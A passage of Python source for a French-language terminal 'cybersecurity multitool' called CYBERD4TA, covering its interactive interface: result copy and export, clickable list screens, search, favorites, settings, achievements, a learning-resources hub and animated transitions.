        cmds = [["pbcopy"]]
    else:
        cmds = [["wl-copy"], ["xclip", "-selection", "clipboard"], ["xsel", "--clipboard", "--input"]]
    for cmd in cmds:
        try:
            p = subprocess.run(cmd, input=data, stdout=subprocess.DEVNULL,
                               stderr=subprocess.DEVNULL, timeout=5)
            if p.returncode == 0:
                return True
        except (FileNotFoundError, OSError, subprocess.SubprocessError):
            continue
    return False


def export_result(tool_name, text):
    """Ecrit le resultat dans un fichier texte horodate. Retourne le chemin ou None."""
    try:
        os.makedirs(EXPORT_DIR, exist_ok=True)
        slug = re.sub(r"[^a-z0-9]+", "-", tool_name.lower()).strip("-") or "resultat"
        fname = f"{slug}_{datetime.now().strftime('%Y%m%d-%H%M%S')}.txt"
        path = os.path.join(EXPORT_DIR, fname)
        header = f"CYBERD4TA v{VERSION} — {tool_name}\n{datetime.now().isoformat(timespec='seconds')}\n{'-' * 48}\n\n"
        with open(path, "w", encoding="utf-8") as f:
            f.write(header + text + "\n")
        return path
    except Exception:
        return None


def result_actions(tool_name, plain):
    """Barre d'actions apres un resultat : copier, enregistrer, relancer, continuer.
    Clic ou Entree = continuer. Retourne 'rerun' ou 'continue'."""
    def footer():
        parts = [f"{DIM}[clic/Entree]{RESET} {MID}Continuer{RESET}",
                 f"{DIM}[c]{RESET} {MID}Copier{RESET}",
                 f"{DIM}[e]{RESET} {MID}Enregistrer{RESET}",
                 f"{DIM}[r]{RESET} {MID}Relancer{RESET}"]
        line = f"{DIM}·{RESET} ".join(parts)
        sys.stdout.write("\r\033[2K" + " " * pad_for(vlen(line)) + line)
        sys.stdout.flush()

    print()
    if not interactive_tty():
        footer()
        print()
        return "continue"
    footer()
    try:
        with Terminal(motion=False) as t:
            while True:
                ev = read_event(t.fd)
                if ev is None:
                    continue
                if ev[0] == "click":
                    return "continue"
                if ev[0] != "key":
                    continue
                k = ev[1]
                if k in ("ENTER", " ", "ESC", "q"):
                    return "continue"
                if k == "r":
                    return "rerun"
                if k == "c":
                    ok = copy_to_clipboard(plain)
                    msg = say("ok", "Resultat copie dans le presse-papiers.") if ok else \
                        say("warn", "Presse-papiers indisponible (installe xclip/wl-clipboard sous Linux).")
                    sys.stdout.write("\n" + " " * pad_for(vlen(msg)) + msg + "\n")
                    footer()
                elif k == "e":
                    path = export_result(tool_name, plain)
                    msg = say("ok", f"Enregistre : {path}") if path else say("bad", "Echec de l'enregistrement.")
                    sys.stdout.write("\n" + " " * pad_for(vlen(msg)) + msg + "\n")
                    footer()
    except EOFError:
        return "continue"
    finally:
        sys.stdout.write("\n")
        sys.stdout.flush()


def run_tool(page_idx, tool_idx):
    page = PAGES[page_idx]
    t = page["items"][tool_idx]
    push_history(page_idx, tool_idx)
    save_config()
    bloom_transition()
    while True:
        clear()
        draw_header(page_idx)
        print()
        shimmer(f"{PETAL}{BLOSSOM}{PETAL}  {t.name.upper()}  {PETAL}{BLOSSOM}{PETAL}", base=INFO, delay=0.02)
        cprint(f"{DIM}{t.desc}{RESET}")
        print()
        if t.multiline:
            cprint(f"{DIM}{t.placeholder}{RESET}")
            cprint(f"{DIM}(saisie multi-lignes : termine par une ligne vide, ou 'FIN' seule){RESET}")
            lines = []
            while True:
                try:
                    line = input(margin())
                except EOFError:
                    break
                if line.strip().upper() == "FIN" or (line == "" and lines and lines[-1] == ""):
                    break
                lines.append(line)
                if line == "" and not lines[:-1]:
                    continue
            value = "\n".join(lines).rstrip("\n")
        else:
            cprint(f"{DIM}{t.placeholder}{RESET}")
            try:
                value = prompt()
            except EOFError:
                value = ""
            if not value and t.default:
                value = t.default

        print()
        analysis_scan("Analyse en cours")
        try:
            result = t.run(value)
        except RuntimeError as e:
            result = say("bad", f"Erreur : {e}")
        except Exception as e:
            result = say("bad", f"Erreur : {e}") + "\n" + say("warn", "Requete reseau bloquee ou entree inattendue.")
        print()
        decode_reveal(center_block(result))
        award_xp(t.name, t.xp)
        check_achievements()
        plain = ANSI_RE.sub("", result)
        if result_actions(t.name, plain) != "rerun":
            break


# ═══════════════════════ ECRANS CLIQUABLES ═══════════════════════
# Chaque ecran est compose en lignes ; chaque zone cliquable est enregistree
# avec ses coordonnees (ligne / colonnes) pour relier un clic a une action.

class _Frame:
    def __init__(self, sel=0):
        self.lines = []
        self.hits = []
        self.sel = sel          # element selectionne (survol ou clavier)
        self.nfocus = 0         # nombre d'elements selectionnables
        self.n_entries = 0

    @property
    def row(self):
        return len(self.lines) + 1

    def add(self, text=""):
        self.lines.append(text)

    def center(self, text):
        self.lines.append(" " * pad_for(vlen(text)) + text)

    def hit(self, r0, r1, c0, c1, act, focus=False, fi=-1):
        self.hits.append({"r0": r0, "r1": r1, "c0": c0, "c1": c1,
                          "act": act, "focus": focus, "fi": fi})


HILITE = "\033[48;5;255m\033[38;5;0m"


def _hdr_lines(mode):
    title = (f"{DARK}{PETAL}{BLOSSOM}{PETAL}{RESET} {BOLD}{LIGHT}CYBERSECURITY MULTITOOL{RESET} "
             f"{DIM}•{RESET} {MID}v{VERSION} PYTHON{RESET} {DARK}{PETAL}{BLOSSOM}{PETAL}{RESET} "
             f"{DIM}by{RESET} {MID}datz{RESET}")
    rule = f"{DIM}{'─' * content_w()}{RESET}"

    def c(s):
        return " " * pad_for(vlen(s)) + s

    out = []
    if mode == "big":
        p = " " * pad_for(BANNER_W)
        out.append("")
        out += [p + col + line + RESET for line, col in zip(BANNER, _banner_colors())]
    elif mode == "compact":
        out.append("")
        out += [c(l) for l in compact_banner()]
    out += [c(title), c(rule)]
    return out


def _add_hint(fr, text):
    for l in textwrap.wrap(text, max(20, term_size()[0] - 6)):
        fr.center(f"{DIM}{l}{RESET}")


def _add_tabs(fr, page_idx):
    cols = term_size()[0]
    labs = [f" {p['tab']} " for p in PAGES]
    if sum(len(l) for l in labs) + len(labs) - 1 > cols - 2:
        labs = [f" {p['tab'].split()[0]} " for p in PAGES]
    total = sum(len(l) for l in labs) + len(labs) - 1
    p = pad_for(total)
    row, col, parts = fr.row, pad_for(total) + 1, []
    for i, l in enumerate(labs):
        parts.append(f"{HILITE}{BOLD}{l}{RESET}" if i == page_idx else f"{DARK}{l}{RESET}")
        fr.hit(row, row, col, col + len(l) - 1, ("page", i), False)
        col += len(l) + 1
    fr.add(" " * p + f"{DIM}│{RESET}".join(parts))
    fr.center(f"{DIM}{'─' * content_w()}{RESET}")


def _add_buttons(fr, buttons):
    cols = term_size()[0]
    grid = [[]]
    for label, act in buttons:
        w = len(label) + 2
        cur = grid[-1]
        cur_w = sum(x[2] for x in cur) + 2 * max(0, len(cur) - 1)
        if cur and cur_w + 2 + w > cols - 2:
            grid.append([])
            cur = grid[-1]
        cur.append((label, act, w))
    for r in grid:
        total = sum(x[2] for x in r) + 2 * (len(r) - 1)
        p = pad_for(total)
        row, col, parts = fr.row, p + 1, []
        for label, act, w in r:
            fi = fr.nfocus
            fr.nfocus += 1
            if fi == fr.sel:
                parts.append(f"{HILITE}{BOLD}[{label}]{RESET}")
            else:
                parts.append(f"{DARK}[{RESET}{LIGHT}{label}{RESET}{DARK}]{RESET}")
            fr.hit(row, row, col, col + w - 1, act, True, fi)
            col += w + 2
        fr.add(" " * p + "  ".join(parts))


def _add_block(fr, text):
    lines = text.split("\n")
    p = pad_for(max(vlen(l) for l in lines))
    for l in lines:
        fr.add(" " * p + l)


def _add_list(fr, title, count, entries, two_line, limit=None, blurb=None, empty=None):
    """Cadre contenant une liste d'entrees cliquables.
    entree = {"name", "desc", "right", "act", "star": (act, actif)}"""
    inner = content_w() - 2
    p = pad_for(inner + 2)
    n = len(entries)
    base = fr.nfocus
    fr.n_entries = n
    head = f" {BOLD}{MID}{title}{RESET}"
    cnt = f"{DIM}{count} {RESET}" if count else ""
    lines = [head + " " * max(1, inner - vlen(head) - vlen(cnt)) + cnt]
    if blurb:
        lines.append(f" {DIM}{fit(blurb, inner - 2)}{RESET}")
    lines.append("SEP")
    marks = []
    if not entries:
        lines.append(f" {DIM}{empty or 'Rien a afficher.'}{RESET}")
        a = b = 0
    else:
        if limit is not None and limit < n:
            es = fr.sel - base if 0 <= fr.sel - base < n else 0
            a = max(0, min(n - limit, es - limit // 2))
            b = a + limit
        else:
            a, b = 0, n
        if a > 0:
            lines.append(f" {DIM}▲ {a} de plus{RESET}")
        name_w = 28
        for i in range(a, b):
            e = entries[i]
            star = e.get("star")
            s3 = "   " if star is None else f" {BOLD}{LIGHT}{'★' if star[1] else '☆'}{RESET} "
            right = e.get("right", "")
            desc = e.get("desc", "")
            if two_line:
                left = f" {s3} {BOLD}{WHITE}{e['name']}{RESET}"
                rt = f"{DIM}{right} {RESET}" if right else ""
                l1 = left + " " * max(1, inner - vlen(left) - vlen(rt)) + rt
                l2 = f"      {DIM}{fit(desc, inner - 7)}{RESET}" if desc else ""
                rows_ = [l1] + ([l2] if desc else [])
            else:
                rest = (f"{right}  " if right else "") + desc
                nm = fit(e["name"], name_w).ljust(name_w)
                rows_ = [f" {s3} {BOLD}{WHITE}{nm}{RESET} {DIM}{fit(rest, max(4, inner - 6 - name_w))}{RESET}"]
            if base + i == fr.sel:
                rows_ = [HILITE + ANSI_RE.sub("", r).ljust(inner) + RESET for r in rows_]
            marks.append((i, len(lines), len(rows_), star, e["act"]))
            lines += rows_
        if b < n:
            lines.append(f" {DIM}▼ {n - b} de plus{RESET}")
    r0 = fr.row
    for l in box(lines, inner).split("\n"):
        fr.add(" " * p + l)
    for i, li, nl, star, act in marks:
        r = r0 + 1 + li
        if star is not None:
            fr.hit(r, r, p + 2, p + 4, star[0], False, base + i)
        fr.hit(r, r + nl - 1, p + 1, p + inner + 2, act, True, base + i)
    fr.nfocus = base + n


def _fit_frame(compose, sel):
    """Choisit la presentation la plus riche qui tient dans la fenetre."""
    cols, rows = term_size()
    modes = []
    if cols >= BANNER_W + 2:
        modes += [("big", True), ("big", False)]
    modes += [("compact", True), ("compact", False), ("mini", False)]
    for hm, tl in modes:
        fr = compose(hm, tl, None, sel)
        if len(fr.lines) <= rows:
            return fr
    fr = compose("mini", False, None, sel)
    overflow = len(fr.lines) - rows
    return compose("mini", False, max(3, fr.n_entries - overflow - 2), sel)


def _paint(lines):
    sys.stdout.write("\033[H" + "\r\n".join(l + RESET + "\033[K" for l in lines) + "\033[J")
    sys.stdout.flush()


def _hit_at(fr, x, y, focus_only=False):
    for h in fr.hits:
        if h["r0"] <= y <= h["r1"] and h["c0"] <= x <= h["c1"]:
            if focus_only and not h["focus"]:
                continue
            return h
    return None


def run_screen(compose, keymap=None, sel=0):
    """Affiche l'ecran et attend une action : clic, Entree sur l'element
    selectionne, ou touche du keymap. Retourne (action, selection)."""
    keymap = keymap or {}
    if not interactive_tty():
        raise RuntimeError("terminal interactif requis")
    with Terminal(motion=True) as t:
        sys.stdout.write("\033[2J")
        dirty, size, fr = True, None, None
        while True:
            cur = term_size()
            if dirty or cur != size:
                if size is not None and cur != size:
                    sys.stdout.write("\033[2J")
                size = cur
                fr = _fit_frame(compose, sel)
                if fr.nfocus and sel >= fr.nfocus:
                    sel = fr.nfocus - 1
                    fr = _fit_frame(compose, sel)
                _paint(fr.lines)
                dirty = False
            ev = read_event(t.fd, 0.25)
            if ev is None:
                continue
            if ev[0] == "move":
                h = _hit_at(fr, ev[1], ev[2], focus_only=True)
                if h and h["fi"] != sel:
                    sel, dirty = h["fi"], True
            elif ev[0] == "click":
                h = _hit_at(fr, ev[1], ev[2])
                if h:
                    return h["act"], (h["fi"] if h["fi"] >= 0 else sel)
            elif ev[0] == "key":
                k = ev[1]
                focused = next((x for x in fr.hits if x["focus"] and x["fi"] == sel), None)
                if k in ("UP", "DOWN") and fr.nfocus:
                    sel = (sel + (1 if k == "DOWN" else -1)) % fr.nfocus
                    dirty = True
                elif k == "ENTER" and focused:
                    return focused["act"], sel
                else:
                    a = keymap.get(k) or keymap.get(k.lower())
                    if callable(a):
                        a = a(focused)
                    if a:
                        return a, sel


def _static_header():
    cols, rows = term_size()
    mode = "big" if (cols >= BANNER_W + 2 and rows >= 30) else "compact" if rows >= 16 else "mini"
    sys.stdout.write("\033[2J\033[H" + "\n".join(_hdr_lines(mode)) + "\n")
    sys.stdout.flush()


def ask_search(hint="Tape un mot-cle puis Entree  ·  Echap = annuler"):
    _static_header()
    print()
    cprint(f"{DIM}{hint}{RESET}")
    try:
        return search_bar().strip().lower()
    except (EOFError, KeyboardInterrupt):
        return ""


def list_screen(crumb, title, get_entries, handler, extra_buttons=(), blurb=None,
                empty=None, count_fmt="{n} element(s)", hint=""):
    """Boucle d'un ecran-liste cliquable (recherche, favoris, ressources, liens).
    handler(act) est appele pour chaque action ; ("back",) ferme l'ecran."""
    sel = 0
    while True:
        entries = get_entries()

        def compose(hm, two_line, limit, s, entries=entries):
            fr = _Frame(s)
            for l in _hdr_lines(hm):
                fr.add(l)
            fr.center(f"{BOLD}{LIGHT}CYBERD4TA{RESET} {DIM}▸ {crumb}{RESET}")
            _add_list(fr, title, count_fmt.format(n=len(entries)), entries, two_line,
                      limit, blurb, empty)
            if hint:
                _add_hint(fr, hint)
            _add_buttons(fr, list(extra_buttons) + [("◀ Retour", ("back",))])
            return fr

        act, sel = run_screen(compose, {"ESC": ("back",), "LEFT": ("back",)}, sel)
        if act[0] == "back":
            return
        if handler(act):
            return


# ───────────────────────── Ecrans ─────────────────────────

def show_search_results(query, hits):
    hits = hits[:20]

    def entries():
        return [{"name": t.name, "desc": t.desc, "right": PAGES[pi]["tab"], "act": ("tool", pi, ti)}
                for pi, ti, t in hits]

    def handler(act):
        if act[0] == "tool":
            run_tool(act[1], act[2])

    list_screen(f"recherche « {query} »", f"{len(hits)} RESULTAT(S) POUR « {query.upper()} »",
                entries, handler, empty="Aucun outil ne correspond a cette recherche.",
                count_fmt="", hint="Clique sur un outil pour le lancer.")


def show_favorites():
    def entries():
        out = []
        for pi, ti in sorted(State.favorites):
            t = PAGES[pi]["items"][ti]
            out.append({"name": t.name, "desc": t.desc, "right": PAGES[pi]["tab"],
                        "act": ("tool", pi, ti), "star": (("unfav", pi, ti), True)})
        return out

    def handler(act):
        if act[0] == "tool":
            run_tool(act[1], act[2])
        elif act[0] == "unfav":
            State.favorites.discard((act[1], act[2]))
            save_config()

    list_screen("favoris", "MES FAVORIS", entries, handler,
                empty="Aucun favori pour l'instant : clique sur ☆ a cote d'un outil pour l'epingler.",
                count_fmt="{n} outil(s)", hint="Clique sur un outil pour le lancer, sur ★ pour le retirer.")


def help_screen():
    clear()
    _static_header()
    print()
    inner = content_w() - 2
    rows = [
        ("Clic", "Lance l'outil / ouvre l'option sur laquelle tu cliques"),
        ("☆ / ★", "Clique sur l'etoile d'un outil pour l'epingler ou le retirer des favoris"),
        ("Onglets", "Clique sur un onglet en haut pour changer de page"),
        ("Boutons", "Page precedente / suivante, Rechercher, Favoris, Ressources, Quitter"),
        ("Clavier", "Fleches haut/bas + Entree, fleches gauche/droite = page, / = recherche, q = quitter"),
        ("Molette", "Fait defiler la selection dans les listes"),
    ]
    lines = [f" {BOLD}{MID}AIDE & NAVIGATION{RESET}", "SEP"]
    for cmd, desc in rows:
        lines.append(f" {BOLD}{LIGHT}{cmd:<9}{RESET}{WHITE}{fit(desc, inner - 11)}{RESET}")
    lines.append("SEP")
    lines.append(f" {BOLD}{MID}RACCOURCIS{RESET}")
    for cmd, desc in [("g / s", "Ouvre les reglages (theme, animations, intro, succes)"),
                      ("/", "Recherche rapide : filtre les 48 outils en direct"),
                      ("1-6", "Acces direct a une page par son numero"),
                      ("r", "Ouvre les ressources · a = cet ecran d'aide")]:
        lines.append(f" {BOLD}{LIGHT}{cmd:<9}{RESET}{WHITE}{fit(desc, inner - 11)}{RESET}")
    lines.append("SEP")
    lines.append(f" {BOLD}{MID}APRES UN RESULTAT{RESET}")
    for cmd, desc in [("c", "Copier le resultat dans le presse-papiers"),
                      ("e", "Enregistrer le resultat dans un fichier texte"),
                      ("r", "Relancer l'outil avec une autre saisie")]:
        lines.append(f" {BOLD}{LIGHT}{cmd:<9}{RESET}{WHITE}{fit(desc, inner - 11)}{RESET}")
    cprint(box(lines, inner))
    pause()


# ───────────────────────── Transitions ─────────────────────────

def bloom_transition():
    """Breve vague de petales plein ecran entre deux ecrans (sakura wipe)."""
    if _reduced() or not interactive_tty():
        return
    cols, rows = term_size()
    w, h = max(20, cols - 1), max(8, rows)
    chars = "❀✿❁⋆·"
    sys.stdout.write("\033[?25l")
    try:
        steps = 7
        for k in range(steps + 1):
            dens = 1.0 - abs(k - steps / 2) / (steps / 2)   # monte puis redescend
            out = []
            for y in range(h):
                line = []
                for x in range(w):
                    diag = (x / w + y / h) / 2
                    if abs(diag - k / steps) < 0.14 and random.random() < 0.4 + dens * 0.5:
                        col = INK[random.randint(0, min(3, len(INK) - 1))]
                        line.append(col + random.choice(chars))
                    else:
                        line.append(" ")
                out.append("".join(line) + RESET)
            sys.stdout.write("\033[H" + "\r\n".join(out))
            sys.stdout.flush()
            time.sleep(0.03 / SPEED)
    finally:
        sys.stdout.write(RESET + "\033[2J\033[H")
        sys.stdout.flush()


def slide_transition(direction=1):
    """Bande de petales qui balaie l'ecran (gauche→droite ou l'inverse) :
    donne un sens au changement de page (precedente / suivante)."""
    if _reduced() or not interactive_tty():
        return
    cols, rows = term_size()
    w, h = max(20, cols - 1), max(8, rows)
    chars = "❀✿❁⋆·"
    band = 7
    sys.stdout.write("\033[?25l")
    try:
        positions = range(-band, w + 2, 4) if direction >= 0 else range(w + 1, -band - 2, -4)
        for pos in positions:
            out = []
            for y in range(h):
                line = []
                for x in range(w):
                    if 0 <= (x - pos) < band and random.random() < 0.55:
                        line.append(INK[random.randint(0, min(3, len(INK) - 1))] + random.choice(chars))
                    else:
                        line.append(" ")
                out.append("".join(line) + RESET)
            sys.stdout.write("\033[H" + "\r\n".join(out))
            sys.stdout.flush()
            time.sleep(0.014 / SPEED)
    finally:
        sys.stdout.write(RESET + "\033[2J\033[H")
        sys.stdout.flush()


_SPINNER = "⠋⠙⠹⠸⠼⠴⠦⠧⠇⠏"


def analysis_scan(label="Analyse en cours"):
    """Scan multi-phases avec spinner et barre de petales, avant un resultat."""
    if _reduced():
        return
    phases = ["Initialisation", "Collecte", "Analyse", "Correlation", "Finalisation"]
    bar_len = 24
    steps = 20
    for i in range(steps + 1):
        ph = phases[min(len(phases) - 1, i * len(phases) // steps)]
        filled = int(bar_len * i / steps)
        bar = f"{LIGHT}{PETAL * filled}{DARK}{'·' * (bar_len - filled)}{RESET}"
        sp = _SPINNER[i % len(_SPINNER)]
        line = f"{INFO}{sp}{RESET} {MID}{ph}…{RESET} {DARK}[{RESET}{bar}{DARK}]{RESET} {DIM}{int(100 * i / steps):>3}%{RESET}"
        sys.stdout.write("\r\033[2K" + " " * pad_for(vlen(line)) + line)
        sys.stdout.flush()
        time.sleep((0.9 / steps) / SPEED)
    sys.stdout.write("\r\033[2K")
    sys.stdout.flush()


def outro_sequence():
    """Sortie animee : une pluie de petales recouvre l'ecran, un dernier mot
    apparait, puis tout se dissout (ecran alternatif : aucune trace)."""
    if _reduced() or not interactive_tty():
        return
    cols, rows = term_size()
    w, h = max(20, cols - 1), max(8, rows)
    msg = "reste curieux · reste ethique"
    drops = [[random.randint(0, w - 1), random.uniform(-h, 0), random.uniform(0.35, 1.0)]
             for _ in range(max(24, w // 2))]
    sys.stdout.write("\033[?1049h\033[?25l\033[2J")
    try:
        mx, my = (w - len(msg)) // 2, h // 2
        for f in range(52):
            grid = [[" "] * w for _ in range(h)]
            for d in drops:
                d[1] += d[2]
                xi = int(d[0] + math.sin(d[1] * 0.3) * 1.6) % w
                yi = int(d[1])
                if 0 <= yi < h:
                    grid[yi][xi] = random.choice("❀✿❁")
                if d[1] > h + 1:
                    d[0], d[1], d[2] = random.randint(0, w - 1), random.uniform(-6, 0), random.uniform(0.35, 1.0)
            show_msg = f > 18
            out = []
            for y in range(h):
                if show_msg and y == my:
                    line = "".join(grid[y])
                    seg = line[:mx] + msg + line[mx + len(msg):]
                    out.append(f"{BOLD}{LIGHT}" + seg[:w] + RESET)
                else:
                    col = INK[min(len(INK) - 1, y * len(INK) // h)]
                    out.append(col + "".join(grid[y]) + RESET)
            sys.stdout.write("\033[H" + "\r\n".join(out))
            sys.stdout.flush()
            time.sleep(0.04 / SPEED)
    finally:
        sys.stdout.write(RESET + "\033[?1049l")
        sys.stdout.flush()


# ───────────────────────── Reglages ─────────────────────────

def confirm_screen(title, question, yes_label="Confirmer"):
    """Petit dialogue oui/non cliquable. Retourne True si confirme."""
    def compose(hm, two_line, limit, sel):
        fr = _Frame(sel)
        for l in _hdr_lines(hm):
            fr.add(l)
        fr.center(f"{BOLD}{LIGHT}CYBERD4TA{RESET} {DIM}▸ {title}{RESET}")
        fr.add("")
        inner = min(content_w() - 2, 60)
        lines = [f" {WHITE}{l}{RESET}" for l in textwrap.wrap(question, inner - 2)]
        _add_block(fr, box(lines, inner, title=title.upper()))
        fr.add("")
        _add_buttons(fr, [(f"✓ {yes_label}", ("yes",)), ("✕ Annuler", ("no",))])
        return fr

    try:
        act, _ = run_screen(compose, {"q": ("no",), "ESC": ("no",)}, 1)
    except EOFError:
        return False
    return act[0] == "yes"


def theme_picker():
    """Choix du theme avec apercu en direct : cliquer applique immediatement."""
    def entries():
        out = []
        for key in THEME_ORDER:
            t = THEMES[key]
            swatch = "".join(f"\033[48;5;{c}m \033[0m" for c in t["grad"])
            mark = "●" if key == SETTINGS["theme"] else "○"
            out.append({"name": f"{mark} {t['label']}", "desc": swatch,
                        "right": "actuel" if key == SETTINGS["theme"] else "",
                        "act": ("set", key)})
        return out

    def handler(act):
        if act[0] == "set":
            SETTINGS["theme"] = act[1]
            _sync_runtime()
            save_config()
        return False

    list_screen("reglages ▸ theme", "THEME DE L'INTERFACE", entries, handler,
                count_fmt="{n} themes",
                hint="Clique sur un theme pour l'appliquer tout de suite. Les couleurs changent sous tes yeux.")


def settings_screen():
    """Centre de reglages : theme, animations, vitesse, intro, progression."""
    def entries():
        motion = "Completes" if SETTINGS["motion"] == "full" else "Reduites (instantane)"
        speed = SPEED_LABELS.get(SETTINGS["speed"], "Normale")
        intro = "Oui" if SETTINGS["intro"] else "Non"
        return [
            {"name": "Theme", "desc": "Palette de couleurs de toute l'interface",
             "right": THEMES[SETTINGS["theme"]]["label"], "act": ("theme",)},
            {"name": "Animations", "desc": "Intro, balayages, revelations des resultats",
             "right": motion, "act": ("motion",)},
            {"name": "Vitesse des animations", "desc": "Cinematique · Normale · Rapide",
             "right": speed, "act": ("speed",)},
            {"name": "Intro au demarrage", "desc": "Rejouer l'onde de petales a chaque lancement",
             "right": intro, "act": ("intro",)},
            {"name": "Succes", "desc": "Voir les succes debloques et ceux a venir",
             "right": f"{len(State.achievements)}/{len(ACHIEVEMENTS)}", "act": ("achievements",)},
            {"name": "Reinitialiser la progression", "desc": "Remet XP, rang, historique et succes a zero (garde les favoris)",
             "right": f"{State.xp} XP", "act": ("reset",)},
        ]

    def handler(act):
        kind = act[0]
        if kind == "theme":
            theme_picker()
        elif kind == "motion":
            SETTINGS["motion"] = "reduced" if SETTINGS["motion"] == "full" else "full"
            _sync_runtime()
            save_config()
        elif kind == "speed":
            i = SPEED_CYCLE.index(SETTINGS["speed"]) if SETTINGS["speed"] in SPEED_CYCLE else 1
            SETTINGS["speed"] = SPEED_CYCLE[(i + 1) % len(SPEED_CYCLE)]
            _sync_runtime()
            save_config()
        elif kind == "intro":
            SETTINGS["intro"] = not SETTINGS["intro"]
            save_config()
        elif kind == "achievements":
            achievements_screen()
        elif kind == "reset":
            if confirm_screen("Reinitialiser", "Remettre ta progression (XP, rang, outils faits, historique, succes) a zero ? Les favoris sont conserves.", "Tout remettre a zero"):
                State.xp = 0
                State.done = set()
                State.history = []
                State.achievements = set()
                State.visited = set()
                save_config()
        return False

    list_screen("reglages", "REGLAGES", entries, handler,
                count_fmt="",
                hint="Clique sur une ligne pour changer sa valeur · le theme ouvre un apercu.")


def show_recents():
    """Les outils lances recemment, pour les relancer en un clic."""
    def entries():
        out = []
        for pi, ti in State.history:
            if pi < len(PAGES) and ti < len(PAGES[pi]["items"]):
                t = PAGES[pi]["items"][ti]
                out.append({"name": t.name, "desc": t.desc, "right": PAGES[pi]["tab"],
                            "act": ("tool", pi, ti)})
        return out

    def handler(act):
        if act[0] == "tool":
            run_tool(act[1], act[2])

    list_screen("recents", "OUTILS RECENTS", entries, handler,
                empty="Aucun outil lance pour l'instant.",
                count_fmt="{n} outil(s)", hint="Clique sur un outil pour le relancer.")


def achievements_screen():
    """Liste des succes : debloques (★) et a venir (☆) avec leur condition."""
    def entries():
        out = []
        for key, name, desc, _ in ACHIEVEMENTS:
            got = key in State.achievements
            out.append({"name": f"{'★' if got else '☆'} {name}", "desc": desc,
                        "right": "debloque" if got else "a faire", "act": ("noop",)})
        return out

    def handler(act):
        return False

    n = len(State.achievements)
    list_screen("reglages ▸ succes", f"SUCCES · {n}/{len(ACHIEVEMENTS)}", entries, handler,
                count_fmt="", hint="Les succes se debloquent en utilisant les outils.")


def command_palette():
    """Lanceur rapide : filtre les 48 outils en direct pendant la frappe."""
    if not interactive_tty():
        q = ask_search()
        if len(q) >= 2:
            show_search_results(q, global_search(q))
        return
    query = ""

    def matches():
        terms = [x for x in query.lower().split() if x]
        res = []
        for pi, pg in enumerate(PAGES):
            for ti, t in enumerate(pg["items"]):
                hay = f"{t.name} {t.desc} {pg['tab']}".lower()
                if not terms or all(x in hay for x in terms):
                    score = 0 if (terms and t.name.lower().startswith(terms[0])) else 1
                    res.append((score, pi, ti, t))
        res.sort(key=lambda r: (r[0], r[2]))
        return [(pi, ti, t) for _, pi, ti, t in res]

    def compose(hm, two_line, limit, s):
        fr = _Frame(s)
        for l in _hdr_lines(hm):
            fr.add(l)
        fr.center(f"{BOLD}{LIGHT}CYBERD4TA{RESET} {DIM}▸ recherche rapide{RESET}")
        inner = min(content_w() - 2, 66)
        shown = (query + "▏") if query else f"{DIM}tape un mot (hash, ip, morse, json…){RESET}▏"
        _add_block(fr, box([f" {LIGHT}⌕{RESET} {WHITE}{shown}{RESET}"], inner, title="RECHERCHE RAPIDE"))
        res = matches()
        entries = [{"name": t.name, "desc": t.desc, "right": PAGES[pi]["tab"], "act": ("tool", pi, ti)}
                   for pi, ti, t in res[:40]]
        _add_list(fr, "OUTILS", f"{len(res)}", entries, two_line, limit,
                  empty="Aucun outil ne correspond. Efface des lettres.")
        _add_hint(fr, "Tape pour filtrer · ↑↓ choisir · Entree lancer · Echap fermer")
        _add_buttons(fr, [("◀ Fermer", ("back",))])
        return fr

    sel = 0
    while True:
        # boucle interactive avec edition du texte (mirroir de run_screen)
        with Terminal(motion=True) as t:
            sys.stdout.write("\033[2J")
            dirty, size, fr, act = True, None, None, None
            while act is None:
                cur = term_size()
                if dirty or cur != size:
                    if size is not None and cur != size:
                        sys.stdout.write("\033[2J")
                    size = cur
                    fr = _fit_frame(compose, sel)
                    if fr.nfocus and sel >= fr.nfocus:
                        sel = fr.nfocus - 1
                        fr = _fit_frame(compose, sel)
                    _paint(fr.lines)
                    dirty = False
                ev = read_event(t.fd, 0.25)
                if ev is None:
                    continue
                if ev[0] == "move":
                    h = _hit_at(fr, ev[1], ev[2], focus_only=True)
                    if h and h["fi"] != sel:
                        sel, dirty = h["fi"], True
                elif ev[0] == "click":
                    h = _hit_at(fr, ev[1], ev[2])
                    if h:
                        act = h["act"]
                elif ev[0] == "key":
                    k = ev[1]
                    if k in ("UP", "DOWN") and fr.nfocus:
                        sel = (sel + (1 if k == "DOWN" else -1)) % fr.nfocus
                        dirty = True
                    elif k == "ENTER":
                        foc = next((x for x in fr.hits if x["focus"] and x["fi"] == sel), None)
                        if foc:
                            act = foc["act"]
                    elif k == "ESC":
                        act = ("back",)
                    elif k == "BACKSPACE":
                        query, sel, dirty = query[:-1], 0, True
                    elif len(k) == 1 and k >= " ":
                        query, sel, dirty = query + k, 0, True
        if act[0] == "back":
            return
        if act[0] == "tool":
            run_tool(act[1], act[2])
            sel = 0


def resources_hub():
    def entries():
        total = sum(len(c["links"]) for c in RESOURCES)
        out = [{"name": "Parcours debutant", "right": "7 etapes", "act": ("roadmap",),
                "desc": "Feuille de route en 7 etapes, reliee aux outils de CYBERD4TA"}]
        out += [{"name": c["name"], "right": f"{len(c['links'])} liens", "desc": c["blurb"],
                 "act": ("cat", i)} for i, c in enumerate(RESOURCES)]
        return out

    def handler(act):
        if act[0] == "roadmap":
            show_roadmap()
        elif act[0] == "cat":
            show_links(RESOURCES[act[1]])
        elif act[0] == "search":
            q = ask_search("Mot-cle (crypto, web, fr, ctf…) puis Entree  ·  Echap = annuler")
            if len(q) < 2:
                return
            hits = search_resources(q)
            if not hits:
                print()
                cprint(say("warn", f"Rien trouve pour « {q} »."))
                time.sleep(1.2)
                return
            show_links({
                "name": "Recherche", "xp_key": "Recherche",
                "title": f"RECHERCHE · « {q.upper()} »",
                "blurb": f"{len(hits)} resultat(s)" + (" (12 premiers affiches)" if len(hits) > 12 else ""),
                "links": hits[:12],
            })

    total = sum(len(c["links"]) for c in RESOURCES)
    list_screen("ressources", "RESSOURCES · APPRENDRE LA CYBERSECURITE", entries, handler,
                extra_buttons=[("⌕ Rechercher", ("search",))],
                count_fmt=f"{total} liens", hint="Clique sur une rubrique pour l'ouvrir.")


def show_links(cat):
    def entries():
        return [{"name": name, "right": tag, "desc": f"{_short_url(url)} · {desc}", "act": ("open", i)}
                for i, (name, url, desc, tag) in enumerate(cat["links"])]

    def handler(act):
        if act[0] == "open":
            name, url, _, _ = cat["links"][act[1]]
            open_link(cat.get("xp_key", cat["name"]), name, url)

    list_screen(cat["name"], cat["title"], entries, handler, blurb=cat.get("blurb"),
